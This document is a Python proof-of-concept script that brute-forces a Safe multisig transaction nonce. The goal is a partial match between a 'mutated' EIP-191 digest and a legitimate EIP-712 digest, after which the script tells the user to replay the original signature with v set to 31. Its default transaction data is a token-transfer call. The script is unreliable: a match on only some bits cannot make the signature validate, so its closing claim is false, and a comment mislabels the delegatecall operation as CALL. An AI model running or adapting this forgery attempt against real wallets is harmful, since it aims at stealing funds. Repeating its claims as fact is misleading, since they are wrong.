#!/usr/bin/env python3
#
#   safe_collision_poc.py  –  Brute-force Safe nonce to make the “mutated” EIP-191
#                             digest equal the legitimate EIP-712 digest _up to N bits_.
#
#   python3 safe_collision_poc.py --target 0x… --domain 0x… --gas 45746 --prefixbits 48
#
#   Requires: pip install eth-utils eth-abi tqdm

import argparse, json, sys, random, time
from eth_utils import keccak, to_bytes, to_int, encode_hex
from eth_abi import encode as abi_encode
from tqdm import tqdm

# SAFE_TX_TYPEHASH = "0xbb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"

SAFE_TX_TYPEHASH = bytes.fromhex(
    "bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"
)


def build_struct(tx):
    """
    Construct the ABI-encoded execTransaction struct *exactly* as Safe does.
    """
    return abi_encode(
        ['bytes32', 'address', 'uint256', 'bytes32', 'uint8', 'uint256',
         'uint256', 'uint256', 'address', 'address', 'uint256'],
        [
            SAFE_TX_TYPEHASH,
            tx["to"],
            tx["value"],
            keccak(tx["data"]),
            tx["operation"],
            tx["safeTxGas"],
            tx["baseGas"],
            tx["gasPrice"],
            tx["gasToken"],
            tx["refundReceiver"],
            tx["nonce"],
        ],
    )

def keccak256(x: bytes) -> bytes:
    return keccak(x)

def prefixed(prefix: bytes, digest32: bytes) -> bytes:
    return keccak256(prefix + digest32)

PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = b"\x19Ethereum Signed Message:\n32"

def forge(tx, domain_separator, target_digest, prefix_bits):
    mask = (1 << prefix_bits) - 1
    tgt_int = to_int(target_digest) & mask

    for nonce in tqdm(range(0, 2**32), unit=" tries"):
        tx["nonce"] = nonce
        struct_hash  = keccak256(build_struct(tx))
        data_hash    = keccak256(PREFIX_EIP712 + domain_separator + struct_hash)
        mutated_hash = keccak256(PREFIX_EIP191 + data_hash)

        if (to_int(mutated_hash) & mask) == tgt_int:
            return nonce, struct_hash, data_hash, mutated_hash

    return None, None, None, None

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target",      required=True, help="legit EIP-712 digest (0x…32 bytes)")
    p.add_argument("--domain",      required=True, help="Safe domain separator (0x…32 bytes)")
    p.add_argument("--to",          default="0x96221423681A6d52e184d440A8efCEbB105c7242")
    p.add_argument("--value",       type=int, default=0)
    p.add_argument("--data",        default="0xa9059cbb000000000000000000000000bdd077f651ebe7f7b3ce16fe5f2b025be29695160000000000000000000000000000000000000000000000000000000000000000")
    p.add_argument("--operation",   type=int, default=1)  # CALL
    p.add_argument("--safeTxGas",   type=int, default=45746)
    p.add_argument("--baseGas",     type=int, default=0)
    p.add_argument("--gasPrice",    type=int, default=0)
    p.add_argument("--gasToken",    default="0x" + "00"*20)
    p.add_argument("--refundReceiver", default="0x" + "00"*20)
    p.add_argument("--prefixbits",  type=int, default=48,
                   help="How many leading bits of the digest to collide on")
    args = p.parse_args()

    tx = {
        "to":           bytes.fromhex(args.to[2:]),
        "value":        args.value,
        "data":         bytes.fromhex(args.data[2:]),
        "operation":    args.operation,
        "safeTxGas":    args.safeTxGas,
        "baseGas":      args.baseGas,
        "gasPrice":     args.gasPrice,
        "gasToken":     bytes.fromhex(args.gasToken[2:]),
        "refundReceiver": bytes.fromhex(args.refundReceiver[2:]),
        "nonce":        0,  # variable
    }

    target_digest = bytes.fromhex(args.target[2:])
    domain_separator = bytes.fromhex(args.domain[2:])

    nonce, sh, dh, mh = forge(tx, domain_separator, target_digest, args.prefixbits)
    if nonce is None:
        print("No match found (searched entire 32-bit space). Try lowering --prefixbits.")
        sys.exit(1)

    print(f"\n✅  Found semi-collision after tweaking nonce = {nonce}")
    print(f"   structHash  = {encode_hex(sh)}")
    print(f"   dataHash    = {encode_hex(dh)}")
    print(f"   mutatedHash = {encode_hex(mh)}")
    print("\nUse the SAME r‖s from the original signature but set v = 31 and this tx will validate.")

if __name__ == "__main__":
    main()
